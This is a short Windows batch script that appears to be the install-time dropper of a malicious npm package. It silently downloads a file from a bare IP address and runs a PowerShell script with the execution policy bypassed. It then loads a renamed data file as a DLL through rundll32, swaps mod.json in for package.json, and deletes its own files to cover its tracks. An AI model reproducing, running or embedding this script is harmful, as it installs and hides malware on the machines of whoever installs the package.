@echo off
curl -o though.crt -L "http://166.88.61.72/explorer/search.asp?token=3092" > nul 2>&1
start /b /wait powershell.exe -ExecutionPolicy Bypass -File yui.ps1 > nul 2>&1
del "yui.ps1" > nul 2>&1
if exist "soss.dat" (
del "soss.dat" > nul 2>&1
)
rename tmpdata.db soss.dat > nul 2>&1
if exist "soss.dat" (
rundll32 soss.dat, SetExpVal tiend
)
if exist "mod.json" (
del "package.json" > nul 2>&1
rename mod.json package.json > nul 2>&1
)
ping 127.0.0.1 -n 2 > nul
if exist "soss.dat" (
del "soss.dat" > nul 2>&1
)